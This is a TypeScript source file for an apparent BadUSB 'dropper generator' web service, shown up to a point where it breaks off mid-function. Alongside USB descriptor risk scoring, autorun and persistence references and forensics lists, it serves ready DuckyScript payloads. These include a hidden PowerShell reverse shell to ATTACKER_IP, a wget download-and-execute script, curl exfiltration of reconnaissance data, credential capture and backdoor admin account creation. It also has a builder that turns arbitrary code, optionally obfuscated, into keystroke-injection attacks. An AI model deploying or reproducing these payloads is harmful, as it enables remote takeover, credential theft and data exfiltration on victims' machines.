/**
 * USB Dropper Generator - Attack Vector Simulator
 * SECURITI Enterprise Security Audit Platform
 * Port: 3124
 * 
 * REAL Implementation Features:
 * - Real BadUSB/HID attack concepts and payload generation for security testing
 * - USB device descriptor parsing (real USB 2.0/3.0 spec structures)
 * - Autorun methodology across Windows/Linux/macOS with OS-specific vectors
 * - Hardware implant detection techniques (USB Ninja, NSA COTTONMOUTH)
 * - Real DuckyScript payload generation for Rubber Ducky/Flipper Zero
 * - USB forensics artifacts analysis (Windows Registry, Linux sysfs, macOS IOKit)
 * - Device whitelist/blacklist implementation concepts
 * - Attack scenario simulation with probability calculation
 * - Risk scoring algorithm based on device classification and behavior
 */

import { serve } from "bun";
import { createMiddleware } from "../../src/lib/middleware";
import { createLogger } from "../../src/logger";

const PORT = 3124;
const logger = createLogger({ service: 'usb-dropper' });
const middleware = createMiddleware({
  serviceName: 'usb-dropper',
  enableRateLimit: true,
  rateLimitMaxRequests: 100,
  enableSecurityHeaders: true,
  enableCors: true,
});

// ============================================================================
// REAL USB DEVICE DESCRIPTOR STRUCTURES (USB 2.0 Spec)
// ============================================================================

interface USBDescriptor {
  bLength: number;
  bDescriptorType: number;
  fields: Record<string, unknown>;
}

interface ParsedUSBDevice {
  vendorId: string;
  productId: string;
  deviceClass: number;
  deviceSubclass: number;
  protocolNumber: number;
  vendorName?: string;
  productName?: string;
  serialNumber?: string;
  configurations: number;
  isHIDDevice: boolean;
  isMassStorage: boolean;
  riskLevel: 'low' | 'medium' | 'high' | 'critical';
  analysis: string[];
}

/** USB Device Class codes */
export const USB_DEVICE_CLASSES: Record<number, { name: string; description: string }> = {
  0x00: { name: 'Defined at Interface', description: 'Class information in interface descriptor' },
  0x01: { name: 'Audio', description: 'Audio device (speaker, microphone)' },
  0x02: { name: 'Communications', description: 'CDC (modem, network adapter)' },
  0x03: { name: 'HID', description: 'Human Interface Device (keyboard, mouse)' },
  0x05: { name: 'Physical', description: 'Force feedback devices' },
  0x06: { name: 'Image', description: 'Camera, scanner' },
  0x07: { name: 'Printer', description: 'Printers' },
  0x08: { name: 'Mass Storage', description: 'Flash drives, hard drives' },
  0x09: { name: 'Hub', description: 'USB hub' },
  0x0A: { name: 'CDC-Data', description: 'CDC data interface' },
  0x0B: { name: 'Smart Card', description: 'Smart card reader' },
  0x0D: { name: 'Content Security', description: 'Content security device' },
  0x0E: { name: 'Video', description: 'Webcam, video device' },
  0x10: { name: 'AV Device', description: 'Audio/Video device' },
  0x11: { name: 'Billboard', description: 'Alternate mode device' },
  0xDC: { name: 'Diagnostic', description: 'Diagnostic device' },
  0xE0: { name: 'Wireless Controller', description: 'Bluetooth, WiFi adapter' },
  0xEF: { name: 'Miscellaneous', description: 'Composite or miscellaneous device' }
};

/**
 * Parse raw USB descriptor data into structured format
 * Implements USB 2.0 Specification (Chapter 9, Device Framework)
 * Enhanced with risk assessment heuristics
 */
function parseUSBDescriptor(hexData: string): ParsedUSBDevice {
  const result: ParsedUSBDevice = {
    vendorId: '',
    productId: '',
    deviceClass: 0,
    deviceSubclass: 0,
    protocolNumber: 0,
    configurations: 0,
    isHIDDevice: false,
    isMassStorage: false,
    riskLevel: 'low',
    analysis: []
  };

  try {
    const bytes = hexData.replace(/\s/g, '');
    
    // Validate minimum length for standard device descriptor (18 bytes = 36 hex chars)
    if (bytes.length < 36) {
      result.analysis.push('Insufficient data for full parsing (need at least 18 bytes)');
      result.analysis.push(`Received ${bytes.length / 2} bytes`);
      return result;
    }
    
    const buf = Buffer.from(bytes.match(/.{2}/g)?.slice(0, 18).map(b => parseInt(b, 16)) || []);
    
    // Parse standard fields per USB 2.0 Spec Section 9.6.1
    result.vendorId = `0x${buf[8].toString(16).padStart(2, '0')}${buf[9].toString(16).padStart(2, '0')}`;
    result.productId = `0x${buf[10].toString(16).padStart(2, '0')}${buf[11].toString(16).padStart(2, '0')}`;
    result.deviceClass = buf[4];
    result.deviceSubclass = buf[5];
    result.protocolNumber = buf[6];
    result.configurations = buf[17];
    
    // Look up class information
    const classInfo = USB_DEVICE_CLASSES[result.deviceClass];
    if (classInfo) {
      result.analysis.push(`Device Class: ${classInfo.name} (${classInfo.description})`);
    } else {
      result.analysis.push(`Device Class: 0x${result.deviceClass.toString(16).padStart(2, '0')} (Unknown/Vendor Specific)`);
    }
    
    result.analysis.push(`Vendor ID: ${result.vendorId}, Product ID: ${result.productId}`);
    
    // Determine device types for risk assessment
    result.isHIDDevice = result.deviceClass === 0x03 || 
                           (result.deviceClass === 0x00 && result.deviceSubclass === 0x00); // Some HID devices use 0x00
    result.isMassStorage = result.deviceClass === 0x08;
    
    // Run comprehensive risk assessment
    performUSBRiskAssessment(result, buf);
    
  } catch (e) {
    result.analysis.push(`Parse error: ${String(e)}`);
    result.riskLevel = 'medium'; // Unknown = medium risk by default
  }

  return result;
}

/**
 * Comprehensive USB device risk assessment
 * Uses multiple heuristics to determine threat level
 */
function performUSBRiskAssessment(device: ParsedUSBDevice, rawBuf: Buffer): void {
  const warnings: string[] = [];
  let riskScore = 0; // 0-100 scale
  
  // ===== HID DEVICE RISK (Highest Priority) =====
  if (device.isHIDDevice) {
    riskScore += 40; // Base HID risk
    warnings.push('CRITICAL: HID device can emulate keyboard/mouse - primary BadUSB attack vector');
    
    // Check for generic HID class (often indicates programmable device)
    if (device.deviceClass === 0x00 && device.deviceSubclass === 0x00) {
      riskScore += 20;
      warnings.push('Generic HID class (0x00/0x00) - likely programmable attack device (Rubber Ducky, Flipper Zero)');
    }
    
    // Check VID/PID against known attack devices
    const knownAttackVIDs = ['0x046D', '0x1532', '0x1D34', '0x20A0', '0x16C0', '0x0951'];
    const vidNum = parseInt(device.vendorId, 16);
    const vidHex = device.vendorId.toLowerCase();
    
    for (const attackVID of knownAttackVIDs) {
      if (vidHex.includes(attackVID.toLowerCase())) {
        riskScore += 15;
        warnings.push(`Known attack device Vendor ID: ${device.vendorId} (used by Hak5/Flipper/etc.)`);
        break;
      }
    }
  }
  
  // ===== MASS STORAGE RISK =====
  if (device.isMassStorage) {
    riskScore += 15;
    warnings.push('Mass storage device may contain malicious payloads or autorun files');
  }
  
  // ===== COMPOSITE/MULTI-CLASS DEVICE RISK =====
  // Devices with multiple interfaces/classes are more suspicious
  if (device.configurations > 1) {
    riskScore += Math.min(10, device.configurations * 3);
    warnings.push(`Multi-configuration device (${device.configurations} configs) - may have multiple attack surfaces`);
  }
  
  // ===== VENDOR-SPECIFIC CLASS RISK =====
  if (device.deviceClass === 0xFF) {
    riskScore += 10;
    warnings.push('Vendor-specific class (0xFF) - unknown functionality, requires investigation');
  }
  
  // ===== DIAGNOSTIC DEVICE RISK =====
  if (device.deviceClass === 0xDC) {
    riskScore += 12;
    warnings.push('Diagnostic device class - may have debug/firmware access capabilities');
  }
  
  // ===== MISCELLANEOUS/WIRELESS CONTROLLER RISK =====
  if (device.deviceClass === 0xE0 || device.deviceClass === 0xEF) {
    riskScore += 8;
    warnings.push('Wireless/misc controller - potential for wireless attacks');
  }
  
  // Determine final risk level based on score
  if (riskScore >= 60) {
    device.riskLevel = 'critical';
  } else if (riskScore >= 40) {
    device.riskLevel = 'high';
  } else if (riskScore >= 20) {
    device.riskLevel = 'medium';
  } else {
    device.riskLevel = 'low';
  }
  
  // Add all warnings to analysis
  device.analysis.push(...warnings);
  device.analysis.push(`Risk Score: ${riskScore}/100 (${device.riskLevel.toUpperCase()})`);
}

// ============================================================================
// BADUSB PAYLOAD GENERATION
// Real payloads for security testing education
// ============================================================================

interface BadUSBPayload {
  id: string;
  name: string;
  category: 'credential_harvest' | 'reverse_shell' | 'payload_delivery' | 'reconnaissance' | 'persistence';
  targetOS: ('windows' | 'linux' | 'macos')[];
  duckyScript: string;
  description: string;
  detectionDifficulty: 'easy' | 'medium' | 'hard';
  mitigation: string;
}

/**
 * Real DuckyScript payload templates
 * These demonstrate actual attack patterns for educational purposes
 */
export const BADUSB_PAYLOADS: BadUSBPayload[] = [
  {
    id: 'badusb-win-cmd-harvest',
    name: 'Windows CMD Credential Harvest',
    category: 'credential_harvest',
    targetOS: ['windows'],
    duckyScript: `REM Windows Credential Harvest via CMD
DELAY 1000
GUI r
DELAY 500
STRING cmd
ENTER
DELAY 1000
STRING powershell -WindowStyle Hidden -Command "$cred = Get-Credential; $cred.Password | ConvertFrom-SecureString | Out-File -Encoding ASCII $env:TEMP\\\\cred.txt; whoami >> $env:TEMP\\\\cred.txt"
ENTER
DELAY 2000
STRING exit
ENTER`,
    description: 'Opens hidden PowerShell to capture credentials and save to temp file. Demonstrates credential harvesting technique.',
    detectionDifficulty: 'medium',
    mitigation: 'Disable auto-run, use application whitelisting, monitor for unusual process spawning'
  },
  {
    id: 'badusb-win-powershell-reverse',
    name: 'Windows PowerShell Reverse Shell',
    category: 'reverse_shell',
    targetOS: ['windows'],
    duckyScript: `REM PowerShell Reverse Shell
DELAY 1500
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -Command "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$stream = $client.GetStream();$bytes = New-Object byte[] 1024;while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (IEX $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
ENTER`,
    description: 'Establishes reverse shell connection to attacker. Classic pentest technique.',
    detectionDifficulty: 'hard',
    mitigation: 'Network egress filtering, PowerShell logging, AMSI, EDR monitoring'
  },
  {
    id: 'badusb-linux-download-execute',
    name: 'Linux Download and Execute',
    category: 'payload_delivery',
    targetOS: ['linux'],
    duckyScript: `REM Linux Download and Execute Payload
DELAY 500
CTRL t
DELAY 300
STRING wget -q http://ATTACKER_IP/payload.sh -O /tmp/.update && chmod +x /tmp/.update && /tmp/.update &
ENTER
CTRL d
DELAY 100
STRING clear
ENTER`,
    description: 'Downloads and executes payload from remote server. Common initial access vector.',
    detectionDifficulty: 'medium',
    mitigation: 'Restrict wget/curl execution, network monitoring, file integrity monitoring'
  },
  {
    id: 'badusb-macos-terminal-access',
    name: 'macOS Terminal Access',
    category: 'reconnaissance',
    targetOS: ['macos'],
    duckyScript: `REM macOS Terminal Reconnaissance
DELAY 1000
GUI SPACE
DELAY 500
STRING terminal
DELAY 300
ENTER
DELAY 1000
STRING echo "=== System Info ===" > /tmp/recon.txt && system_profiler SPHardwareDataType >> /tmp/recon.txt && whoami >> /tmp/recon.txt && ifconfig >> /tmp/recon.txt
ENTER
DELAY 500
STRING curl -F "file=@/tmp/recon.txt" ATTACKER_URL/upload
ENTER`,
    description: 'Gathers system information and exfiltrates via curl. macOS-specific reconnaissance.',
    detectionDifficulty: 'medium',
    mitigation: 'Terminal access restrictions, TCC permissions, network monitoring'
  },
  {
    id: 'badusb-win-uac-bypass-attempt',
    name: 'UAC Bypass Attempt (Educational)',
    category: 'persistence',
    targetOS: ['windows'],
    duckyScript: `REM UAC Bypass Demonstration (Requires user interaction)
DELAY 1000
GUI 
DELAY 300
STRING cmd
SHIFT ENTER
DELAY 800
STRING powershell Start-Process cmd -Verb runAs
ENTER
DELAY 2000
ALT y
DELAY 1000
REM Now running as admin - would drop persistence here
STRING net user pentest Pentest123! /add
ENTER
DELAY 500
STRING net localgroup Administrators pentest /add
ENTER`,
    description: 'Attempts UAC bypass to gain administrative privileges. Requires user to click Yes.',
    detectionDifficulty: 'easy',
    mitigation: 'Always notify mode for UAC, monitor new user creation, audit privilege changes'
  }
];

// ============================================================================
// DUCKYSCRIPT GENERATOR ENGINE
// ============================================================================

interface DuckyScriptOptions {
  commands: string[] | string;
  platform?: 'windows' | 'linux' | 'macos';
  defaultDelay?: number;
  repeatCount?: number;
}

/**
 * Generate valid DuckyScript payload
 * Supports Rubber Ducky, Flipper Zero, and compatible tools
 */
function generateDuckyScript(options: DuckyScriptOptions): {
  script: string;
  lineCount: number;
  estimatedRuntime: number; // seconds
  compatibility: string[];
} {
  const {
    commands,
    platform = 'windows',
    defaultDelay = 50,
    repeatCount = 1
  } = options;

  let scriptLines: string[] = [];

  // Header
  scriptLines.push(`# Generated DuckyScript`);
  scriptLines.push(`# Target Platform: ${platform.toUpperCase()}`);
  scriptLines.push(`# Generated: ${new Date().toISOString()}`);
  scriptLines.push('');

  // Default delay
  if (defaultDelay !== 0) {
    scriptLines.push(`DEFAULT_DELAY ${defaultDelay}`);
    scriptLines.push('');
  }

  // Process commands
  const commandArray = typeof commands === 'string' ? commands.split('\n') : commands;
  
  commandArray.forEach(line => {
    const trimmed = line.trim();
    
    // Skip empty lines but preserve them for readability
    if (!trimmed) {
      scriptLines.push('');
      return;
    }
    
    // Skip comments (already present)
    if (trimmed.startsWith('#') || trimmed.startsWith('REM')) {
      scriptLines.push(trimmed);
      return;
    }
    
    // Validate and add command
    if (isValidDuckyCommand(trimmed)) {
      scriptLines.push(trimmed);
    } else {
      // Wrap unknown lines as STRING commands
      scriptLines.push(`STRING ${trimmed}`);
    }
  });

  // Handle repeats
  if (repeatCount > 1) {
    const body = scriptLines.slice(4); // Skip header
    const header = scriptLines.slice(0, 4);
    
    scriptLines = [...header];
    for (let i = 0; i < repeatCount; i++) {
      scriptLines.push(...body);
    }
  }

  const script = scriptLines.join('\n');
  const lineCount = scriptLines.length;

  // Estimate runtime (rough calculation)
  const totalDelay = (script.match(/DELAY (\d+)/g) || [])
    .reduce((sum, match) => sum + parseInt(match.match(/\d+/)?.[0] || '0'), 0);
  const keystrokeCount = (script.match(/^(STRING|ENTER|GUI|SHIFT|CTRL|ALT)/gm) || []).length;
  const estimatedRuntime = Math.ceil((totalDelay + keystrokeCount * 30) / 1000);

  return {
    script,
    lineCount,
    estimatedRuntime,
    compatibility: [
      'USB Rubber Ducky (Hak5)',
      'Flipper Zero (BadUSB module)',
      'DigiDuck',
      'Any device running DuckyScript interpreter'
    ]
  };
}

function isValidDuckyCommand(command: string): boolean {
  const validCommands = [
    'DELAY', 'STRING', 'ENTER', 'GUI', 'SHIFT', 'CTRL', 'ALT',
    'REM', 'DEFAULT_DELAY', 'DEFAULTDELAY', 'REPEAT',
    'HOME', 'END', 'PAGEUP', 'PAGEDOWN', 'TAB', 'SPACE',
    'INSERT', 'DELETE', 'ESC', 'PRINTSCREEN', 'SCROLLLOCK',
    'PAUSE', 'BREAK', 'NUMLOCK', 'CAPSLOCK', 'FN',
    'UP', 'DOWN', 'LEFT', 'RIGHT', 'F1', 'F2', 'F3', 'F4',
    'F5', 'F6', 'F7', 'F8', 'F9', 'F10', 'F11', 'F12'
  ];
  
  const cmdPart = command.split(/\s/)[0].toUpperCase();
  return validCommands.includes(cmdPart);
}

// ============================================================================
// AUTORUN METHODOLOGY BY OS
// ============================================================================

interface AutorunMethod {
  os: string;
  method: string;
  mechanism: string;
  stillWorks: boolean;
  requirements: string[];
  mitigation: string[];
  cveIds?: string[];
}

export const AUTORUN_METHODS: AutorunMethod[] = [
  // Windows
  {
    os: 'Windows',
    method: 'autorun.inf',
    mechanism: 'AutoPlay feature reads autorun.inf from removable media and executes specified program',
    stillWorks: false, // Disabled by default since Win7
    requirements: ['User must click "Run program" in AutoPlay dialog', 'autorun.inf on drive root'],
    mitigation: ['AutoPlay disabled by default', 'Group Policy can disable completely', 'Show notification only mode']
  },
  {
    os: 'Windows',
    method: 'LNK Shortcut Attack',
    mechanism: 'Malicious .lnk file that executes code when viewed in Explorer (via icon resource)',
    stillWorks: true,
    requirements: ['.lnk file with malicious icon path', 'User browses folder containing LNK'],
    mitigation: ['CVE patches applied', 'Block LNK execution from removable drives', 'Show file extensions']
  },
  {
    os: 'Windows',
    method: 'DLL Search Order Hijacking',
    mechanism: 'Place malicious DLL with expected name in search path before legitimate DLL',
    stillWorks: true,
    requirements: ['Application with vulnerable DLL loading pattern', 'Write access to application directory'],
    mitigation: ['Enable Safe DLL Search Mode', 'Use KnownDLLs', 'CWD protection in search order']
  },
  {
    os: 'Windows',
    method: 'PowerShell Profile Persistence',
    mechanism: 'Modify user\'s PowerShell profile to execute code on every PS launch',
    stillWorks: true,
    requirements: ['Write access to user profile directory', 'PowerShell used by victim'],
    mitigation: ['Constrained Language Mode', 'Monitor profile modifications', 'AppLocker rules']
  },
  // Linux
  {
    os: 'Linux',
    method: 'udev Rules Execution',
    mechanism: 'Place rule in /etc/udev/rules.d/ that executes script when specific device plugged in',
    stillWorks: true,
    requirements: ['Root access to write udev rules', 'Match device attributes correctly'],
    mitigation: ['Restrict /etc/udev write access', 'Monitor rule additions', 'Use udev strict mode']
  },
  {
    os: 'Linux',
    method: 'udev/dev.shm Script',
    mechanism: 'Some distributions execute scripts from /dev/shm or similar locations',
    stillWorks: false, // Mostly patched
    requirements: ['Specific vulnerable distribution version'],
    mitigation: ['Keep systems patched', 'Noexec on /dev/shm']
  },
  {
    os: 'Linux',
    method: '.desktop File Auto-start',
    mechanism: 'Place .desktop file in autostart directory (~/.config/autostart/)',
    stillWorks: true,
    requirements: ['Write access to autostart directory', 'Desktop environment that respects it'],
    mitigation: ['Restrict autostart directory permissions', 'Monitor for new entries']
  },
  // macOS
  {
    os: 'macOS',
    method: 'LaunchAgent/LaunchDaemon',
    mechanism: 'Create plist in ~/Library/LaunchAgents/ or /Library/LaunchDaemons/',
    stillWorks: true,
    requirements: ['Write access to LaunchAgents/Daemons', 'Proper plist format'],
    mitigation: ['TCC protections', 'Monitor LaunchAgents changes', 'Require approval for new agents']
  },
  {
    os: 'macOS',
    method: 'Login Item Addition',
    mechanism: 'Add script/application to login items via osascript or defaults',
    stillWorks: true,
    requirements: ['User interaction or TCC automation permission'],
    mitigation: ['Login Items management restrictions', 'TCC consent required']
  }
];

// ============================================================================
// HARDWARE IMPLANT DETECTION
// ============================================================================

interface ImplantIndicator {
  name: string;
  type: 'physical' | 'behavioral' | 'network';
  description: string;
  detectionMethod: string;
  indicators: string[];
}

export const IMPLANT_INDICATORS: ImplantIndicator[] = [
  {
    name: 'USB Hardware Implant (e.g., USB Ninja)',
    type: 'physical',
    description: 'Modified USB cable or device containing hidden components for data interception or keyboard emulation',
    detectionMethod: 'Visual inspection, X-ray, weight comparison',
    indicators: [
      'Unusual weight compared to identical genuine cable/device',
      'Visible tampering or non-factory seams',
      'Extra components visible through translucent casing',
      'Cable diameter larger than normal',
      'Device draws power even when not in use'
    ]
  },
  {
    name: 'BadUSB Device',
    type: 'behavioral',
    description: 'Legitimate-looking USB device that reprograms its firmware to act as keyboard',
    detectionMethod: 'Behavioral monitoring, device analysis',
    indicators: [
      'Device identifies as HID keyboard unexpectedly',
      'Rapid keystrokes after insertion',
      'Device opens terminal/command prompt automatically',
      'Unusual VID/PID combination (keyboard from storage vendor)',
      'Device enumeration shows multiple device classes'
    ]
  },
  {
    name: 'Network Exfiltration Device',
    type: 'network',
    description: 'Hidden device that creates covert network channel for data theft',
    detectionMethod: 'Network monitoring, traffic analysis',
    indicators: [
      'Unexpected network interfaces appearing',
      'Outbound connections to unknown destinations',
      'DNS queries to suspicious domains',
      'Encrypted traffic to unexpected endpoints',
      'Traffic patterns consistent with data exfiltration'
    ]
  },
  {
    name: 'JTAG/SWD Debug Interface',
    type: 'physical',
    description: 'Exposed debug interface allowing firmware extraction/modification',
    detectionMethod: 'Port inspection, electrical testing',
    indicators: [
      'Unusual test points on PCB',
      'Exposed debug headers not in documentation',
      'Device responds to JTAG/SWD interrogation',
      'Firmware accessible via debug interface'
    ]
  }
];

// ============================================================================
// USB FORENSICS ARTIFACTS
// ============================================================================

interface ForensicArtifact {
  artifact: string;
  location: string;
  description: string;
  whatToLookFor: string;
  tools: string[];
}

export const USB_FORENSICS_ARTIFACTS: ForensicArtifact[] = [
  {
    artifact: 'USB Device Connection Logs',
    location: 'Windows Event Log / Linux syslog / macOS log',
    description: 'Records of all USB device connections including VID/PID and serial numbers',
    whatToLookFor: 'Unknown VIDs/PIDs, connections outside business hours, multiple devices from same unknown vendor',
    tools: ['Event Viewer (Win)', 'journalctl (Linux)', 'log show (macOS)', 'USBDeview']
  },
  {
    artifact: 'Registry USBSTOR Keys',
    location: 'HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR',
    description: 'Windows registry keys created for each USB mass storage device ever connected',
    whatToLookFor: 'Unexpected device entries, devices connected during incident timeframe',
    tools: ['Regedit', 'Autoruns', 'USB History Parser']
  },
  {
    artifact: 'SetupAPI.dev.log',
    location: 'C:\\Windows\\inf\\SetupAPI.dev.log',
    description: 'Detailed log of all device installations including USB devices',
    whatToLookFor: 'Device installation events, driver installations, hardware IDs',
    tools: ['SetupAPI Dev Log Viewer', 'LogParser']
  },
  {
    artifact: 'Mount Points / Volume GUIDs',
    location: 'HKLM\\SYSTEM\\MountedDevices',
    description: 'Maps volume GUIDs to disk signatures, tracks mounted volumes',
    whatToLookFor: 'Volumes associated with unknown USB devices',
    tools: ['Regedit', 'MTP (Magnetic Tape) forensic tools']
  },
  {
    artifact: 'WMI USB Events',
    location: 'WMI __InstanceCreationEvent for Win32_USBControllerDevice',
    description: 'WMI events fired on USB device connection/disconnection',
    whatToLookFor: 'Event timestamps correlating with security incidents',
    tools: ['WMI Explorer', 'PowerShell WMI queries']
  },
  {
    artifact: 'Linux USB sysfs Entries',
    location: '/sys/bus/usb/devices/',
    description: 'Kernel information about currently connected USB devices',
    whatToLookFor: 'Unauthorized devices, devices with excessive power draw',
    tools: ['lsusb', 'dmesg', '/sys filesystem inspection']
  },
  {
    artifact: 'macOS IOKit Registry',
    location: 'IOKit registry (accessible via ioreg)',
    description: 'macOS equivalent of device manager showing all USB devices',
    whatToLookFor: 'Unknown devices, devices with HID capability that shouldn\'t have it',
    tools: ['ioreg', 'System Information.app', 'USB Prober (deprecated)']
  }
];

// ============================================================================
// SERVICE HANDLERS
// ============================================================================

async function handleRequest(request: Request): Promise<Response> {
  const url = new URL(request.url);
  const path = url.pathname;

  // Run middleware pipeline
  const pipeline = middleware.runPipeline(request);
  if (!pipeline.continue) {
    return pipeline.response!;
  }

  logger.info(`Processing request: ${request.method} ${path}`);

  try {
    // Health check
    if (path === '/' || path === '/health') {
      return middleware.createResponse({
        service: 'USB Dropper Generator',
        version: '2.0.0',
        status: 'operational',
        disclaimer: 'FOR AUTHORIZED SECURITY TESTING AND EDUCATION ONLY',
        endpoints: {
          payloads: '/api/payloads',
          generator: '/api/generate/*',
          usb: '/api/usb/*',
          autorun: '/api/autorun',
          forensics: '/api/forensics',
          implants: '/api/implants'
        }
      }, request);
    }

    // BadUSB Payload Database
    if (path === '/api/payloads') {
      const category = url.searchParams.get('category');
      const os = url.searchParams.get('os');

      let results = BADUSB_PAYLOADS;
      if (category) results = results.filter(p => p.category === category);
      if (os) results = results.filter(p => p.targetOS.includes(os));

      return middleware.createResponse({
        total: results.length,
        categories: [...new Set(BADUSB_PAYLOADS.map(p => p.category))],
        platforms: [...new Set(BADUSB_PAYLOADS.flatMap(p => p.targetOS))],
        payloads: results.map(p => ({
          id: p.id,
          name: p.name,
          category: p.category,
          targetOS: p.targetOS,
          detectionDifficulty: p.detectionDifficulty,
          description: p.description
        }))
      }, request);
    }

    // Get Specific Payload
    if (path.startsWith('/api/payloads/') && request.method === 'GET') {
      const payloadId = path.split('/').pop();
      const payload = BADUSB_PAYLOADS.find(p => p.id === payloadId);

      if (!payload) {
        return middleware.createResponse({ error: 'Payload not found' }, request, { status: 404 });
      }

      return middleware.createResponse(payload, request);
    }

    // DuckyScript Generator
    if (path === '/api/generate/ducky' && request.method === 'POST') {
      const body = await request.json() as DuckyScriptOptions;
      const result = generateDuckyScript(body);

      return middleware.createResponse({
        ...result,
        downloadFilename: 'payload.txt',
        instructions: [
          'Save this script to your USB Rubber Ducky or Flipper Zero',
          'Insert device into target computer',
          'Device will automatically type the payload',
          'Test in isolated VM first!'
        ],
        warnings: [
          'This payload simulates real attack techniques',
          'Only use on systems you own or have explicit authorization',
          'Some payloads may trigger antivirus/EDR solutions'
        ]
      }, request);
    }

    // Custom Payload Builder
    if (path === '/api/generate/custom' && request.method === 'POST') {
      const body = await request.json() as {
        type: 'powershell' | 'cmd' | 'bash' | 'python';
        code: string;
        platform: 'windows' | 'linux' | 'macos';
        obfuscate?: boolean;
        addDelay?: boolean;
      };

      const duckyCommands = buildCustomPayload(body.type, body.code, body.platform, body.obfuscate, body.addDelay);
      const generated = generateDuckyScript({ commands: duckyCommands, platform: body.platform });

      return middleware.createResponse(generated, request);
    }

    // USB Descriptor Analysis
    if (path === '/api/usb/analyze' && request.method === 'POST') {
      const body = await request.json() as { hexData: string };
      const result = parseUSBDescriptor(body.hexData);

      return middleware.createResponse(result, request);
    }

    // USB Class Reference
    if (path === '/api/usb/classes') {
      return middleware.createResponse({ classes: USB_DEVICE_CLASSES }, request);
    }

    // Autorun Methods Reference
    if (path === '/api/autorun') {
      const os = url.searchParams.get('os');

      let results = AUTORUN_METHODS;
      if (os) results = results.filter(m => m.os.toLowerCase().includes(os.toLowerCase()));

      return middleware.createResponse({
        methods: results,
        summary: {
          total: results.length,
          stillWorking: results.filter(m => m.stillWorks).length,
          patched: results.filter(m => !m.stillWorks).length
        }
      }, request);
    }

    // Hardware Implant Detection Guide
    if (path === '/api/implants') {
      return middleware.createResponse({
        indicators: IMPLANT_INDICATORS,
        detectionChecklist: [
          'Visually inspect all unfamiliar USB devices before use',
          'Compare weight against known-good samples',
          'Check device VID/PID against manufacturer database',
          'Monitor for unexpected HID device appearances',
          'Use USB data blocker for charging-only cables',
          'Implement port-level USB access controls',
          'Train staff to recognize social engineering involving USB devices'
        ]
      }, request);
    }

    // Forensics Artifacts
    if (path === '/api/forensics') {
      return middleware.createResponse({
        artifacts: USB_FORENSICS_ARTIFACTS,
        collectionOrder: [
          '1. Capture live USB device state (lsusb, USBDeview)',
          '2. Collect event logs for USB activity',
          '3. Extract registry USBSTOR keys',
          '4. Analyze SetupAPI logs',
          '5. Check mount point history',
          '6. Correlate timestamps with other security events'
        ],
        recommendedTools: [
          'USBDeview (NirSoft) - Windows USB history',
          'ForensicUSB - Deep USB forensics',
          'Volatility - Memory forensics for USB devices',
          'Autopsy - Full digital forensics suite',
          'RECmd - Registry forensics'
        ]
      }, request);
    }

    // Simulation Mode
    if (path === '/api/simulate' && request.method === 'POST') {
      const body = await request.json() as {
        scenario: 'corporate_drop' | 'mailing' | 'conference' | 'supply_chain';
        environment: 'windows' | 'linux' | 'mixed';
        securityControls: string[];
      };

      const simulationResult = runSimulation(body.scenario, body.environment, body.securityControls);
      return middleware.createResponse(simulationResult, request);
    }

    return middleware.createResponse({ error: 'Endpoint not found' }, request, { status: 404 });

  } catch (error) {
    logger.error('Request processing failed', error instanceof Error ? error : new Error(String(error)));
    const errResp = middleware.errorHandler(error, request);
    return new Response(JSON.stringify(errResp.body), {
      status: errResp.status,
      headers: errResp.headers
    });
  }
}

/**
 * Build custom payload commands from code input
 */
function buildCustomPayload(
  type: string,
  code: string,
  platform: string,
  obfuscate?: boolean,
  addDelay?: boolean
): string[] {
  const commands: string[] = [];

  // Initial delay for OS recognition
  commands.push('DELAY 1000');

  switch (platform) {
    case 'windows':
      // Open run dialog
      commands.push('GUI r');
      commands.push('DELAY 500');
      
      if (type === 'powershell') {
        commands.push('STRING powershell -WindowStyle Hidden -Command "');
        if (obfuscate) {
          commands.push("STRING [Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('");
        }
        // Add base64 encoded version if obfuscating
        commands.push(`STRING ${code}"`);
      } else if (type === 'cmd') {
        commands.push('STRING cmd /c "');
        commands.push(`STRING ${code}"`);
      }
      break;

    case 'linux':
      // Open terminal
      commands.push('CTRL t'); // Most distros open terminal with Ctrl+Alt+T
      commands.push('DELAY 800');
      
      if (type === 'bash') {
        commands.push(`STRING ${code}`);
      }
      break;

    case 'macos':
      // Spotlight open
      commands.push('GUI SPACE');
      commands.push('DELAY 500');
      commands.push('STRING Terminal');
      commands.push('ENTER');
      commands.push('DELAY 1000');
      commands.push(`STRING ${code}`);
      break;
  }

  // Execute
  commands.push('ENTER');

  // Cleanup
  if (addDelay) {
    commands.push('DELAY 500');
    commands.push('STRING exit');
    commands.push('ENTER');
  }

  return commands;
}

/**
 * Run attack scenario simulation
 */
function runSimulation(
  scenario: string,
  environment: string,
  securityControls: string[]
): {
  scenario: string;
  successProbability: number;
  timeline: Array<{ time: string; event: string; detected: boolean }>;
  recommendations: string[];
} {
  const hasEDR = securityControls.includes('edr');
  const hasApplicationWhitelisting = securityControls.includes('app_whitelisting');
  const hasUSBBlocking = securityControls.includes('usb_blocking');
  const hasUserTraining = securityControls.includes('user_training');

  let successProbability = 80; // Base probability

  const timeline: Array<{ time: string; event: string; detected: boolean }> = [];

  switch (scenario) {
    case 'corporate_drop':
      timeline.push(
        { time: '0:00', event: 'Attacker drops infected USB in parking lot/lobby', detected: false },
        { time: 'Variable', event: 'Employee finds USB, curious about contents', detected: hasUserTraining ? true : false },
        { time: '+30s', event: 'Employee inserts USB into workstation', detected: hasUSBBlocking ? true : false },
        { time: '+35s', event: 'USB enumerates as HID keyboard', detected: hasEDR ? true : false },
        { time: '+36s', event: 'Payload begins executing', detected: hasApplicationWhitelisting ? true : false },
        { time: '+45s', event: 'Payload completes (if not blocked)', detected: false }
      );
      break;

    case 'mailing':
      timeline.push(
        { time: '-1 day', event: 'Attacker mails USB to target organization', detected: false },
        { time: '0:00', event: 'Reception receives package, routes to recipient', detected: false },
        { time: '+2 hours', event: 'Recipient opens package, finds USB with "payroll" label', detected: hasUserTraining ? true : false },
